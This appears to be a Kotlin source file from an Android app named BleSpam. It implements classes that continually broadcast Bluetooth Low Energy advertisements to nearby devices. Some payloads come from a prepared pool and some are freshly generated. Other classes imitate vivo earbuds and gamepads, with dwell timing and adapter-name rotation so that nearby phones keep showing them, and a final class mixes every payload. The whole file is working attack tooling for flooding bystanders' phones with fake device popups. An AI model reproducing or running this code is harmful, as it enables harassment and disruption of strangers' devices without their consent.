package com.shishirip.blespam.ble

import android.annotation.SuppressLint
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothManager
import android.bluetooth.le.AdvertiseData
import android.content.Context
import android.util.Log
import com.shishirip.blespam.ble.Hex.nextInt
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch

private const val TAG = "BleSpam"

private fun adapterOf(context: Context): BluetoothAdapter? =
    (context.applicationContext.getSystemService(Context.BLUETOOTH_SERVICE) as? BluetoothManager)?.adapter
        ?: BluetoothAdapter.getDefaultAdapter()

/** Base class that owns a coroutine and an advertiser instance. */
abstract class BaseSpammer(protected val context: Context) : BleSpammer {

    @Volatile
    protected var running = false
    private var job: Job? = null

    protected abstract suspend fun run(advertiser: BleAdvertiser)

    override fun start() {
        if (running) return
        running = true
        job = SpamEngine.scope.launch {
            val advertiser = BleAdvertiser(context) { SpamEngine.countPacket() }
            try {
                run(advertiser)
            } catch (error: Throwable) {
                Log.w(TAG, "spammer stopped: ${error.message}")
            } finally {
                advertiser.stop()
                running = false
            }
        }
    }

    override fun stop() {
        running = false
        job?.cancel()
        job = null
    }
}

/** Broadcasts a random entry from a pool that was prepared up front. */
class PoolSpammer(
    context: Context,
    private val payloads: List<AdvertiseData>,
    private val scanResponse: AdvertiseData? = null,
    private val connectable: Boolean = false,
    private val legacyOnly: Boolean = false,
    private val jitter: Boolean = false
) : BaseSpammer(context) {

    override suspend fun run(advertiser: BleAdvertiser) {
        if (payloads.isEmpty()) return
        while (running) {
            advertiser.advertise(payloads.random(), scanResponse, connectable, legacyOnly)
            delay(SpamEngine.nextDelay(jitter))
            advertiser.stop()
        }
    }
}

/** Builds a brand new payload for every single packet. */
class GeneratedSpammer(
    context: Context,
    private val generate: () -> AdvertiseData,
    private val scanResponse: AdvertiseData? = null,
    private val connectable: Boolean = false,
    private val legacyOnly: Boolean = false,
    private val jitter: Boolean = false
) : BaseSpammer(context) {

    override suspend fun run(advertiser: BleAdvertiser) {
        while (running) {
            advertiser.advertise(generate(), scanResponse, connectable, legacyOnly)
            delay(SpamEngine.nextDelay(jitter))
            advertiser.stop()
        }
    }
}

/**
 * vivo earbuds: stay on one model for a few seconds so the phone has time to
 * notice it, refreshing the payload every couple of seconds in between.
 */
class VivoEarbudSpammer(
    context: Context,
    private val earbuds: List<VivoData.Earbud>
) : BaseSpammer(context) {

    override suspend fun run(advertiser: BleAdvertiser) {
        if (earbuds.isEmpty()) return
        while (running) {
            val modelId = earbuds.random().modelId
            val dwellEnds = System.currentTimeMillis() + DWELL_MIN_MS + nextInt((DWELL_MAX_MS - DWELL_MIN_MS + 1).toInt())
            var sinceRefresh = 0L

            advertiser.advertise(
                Payloads.vivoEarbuds(modelId),
                connectable = true,
                legacyOnly = true
            )

            while (running && System.currentTimeMillis() < dwellEnds) {
                val step = SpamEngine.interval.value.toLong()
                delay(step)
                sinceRefresh += step
                if (sinceRefresh >= REFRESH_MS) {
                    advertiser.stop()
                    advertiser.advertise(
                        Payloads.vivoEarbuds(modelId),
                        connectable = true,
                        legacyOnly = true
                    )
                    sinceRefresh = 0L
                }
            }
            advertiser.stop()
        }
    }

    private companion object {
        const val DWELL_MIN_MS = 3000L
        const val DWELL_MAX_MS = 7000L
        const val REFRESH_MS = 2000L
    }
}

/** vivo gamepads: the phone only reacts to a HID advertisement carrying the right name. */
@SuppressLint("MissingPermission")
class VivoGamepadSpammer(
    context: Context,
    private val names: List<String>
) : BaseSpammer(context) {

    override suspend fun run(advertiser: BleAdvertiser) {
        if (names.isEmpty()) return
        val adapter = adapterOf(context)
        val originalName = runCatching { adapter?.name }.getOrNull()
        try {
            while (running) {
                val name = names.random()
                runCatching { adapter?.name = name }
                delay(NAME_SETTLE_MS)
                val data = Payloads.vivoGamepad()
                repeat(BURSTS_PER_NAME) {
                    if (!running) return
                    advertiser.advertise(data, connectable = true, legacyOnly = true)
                    delay(SpamEngine.interval.value.toLong())
                    advertiser.stop()
                }
            }
        } finally {
            if (!originalName.isNullOrEmpty()) runCatching { adapter?.name = originalName }
        }
    }

    private companion object {
        const val BURSTS_PER_NAME = 40
        const val NAME_SETTLE_MS = 600L
    }
}

/** Cycles the adapter's visible name so nearby scanners keep seeing something new. */
@SuppressLint("MissingPermission")
class NameRotationSpammer(
    context: Context,
    private val names: List<String>
) : BaseSpammer(context) {

    override suspend fun run(advertiser: BleAdvertiser) {
        if (names.isEmpty()) return
        val adapter = adapterOf(context)
        val originalName = runCatching { adapter?.name }.getOrNull()
        try {
            while (running) {
                runCatching { adapter?.name = names.random() }
                delay(ROTATE_MS)
            }
        } finally {
            if (!originalName.isNullOrEmpty()) runCatching { adapter?.name = originalName }
        }
    }

    private companion object {
        const val ROTATE_MS = 1000L
    }
}

/**
 * Mixes every payload this app knows about.
 *
 * [legacy] holds payloads that scanners only pick up from a legacy
 * advertisement; everything else may use extended advertising when available.
 */
class EverythingSpammer(
    context: Context,
    private val prepared: List<AdvertiseData>,
    private val generated: List<() -> AdvertiseData>,
    private val legacy: List<AdvertiseData> = emptyList()
) : BaseSpammer(context) {

    override suspend fun run(advertiser: BleAdvertiser) {
        val defaultCount = prepared.size + legacy.size
        if (defaultCount == 0 && generated.isEmpty()) return
        while (running) {
            when (val pick = nextInt(defaultCount + generated.size)) {
                in legacy.indices -> advertiser.advertise(legacy[pick], legacyOnly = true)
                in legacy.size until defaultCount -> advertiser.advertise(prepared[pick - legacy.size])
                else -> advertiser.advertise(generated[pick - defaultCount].invoke())
            }
            delay(SpamEngine.nextDelay(jitter = true))
            advertiser.stop()
        }
    }
}
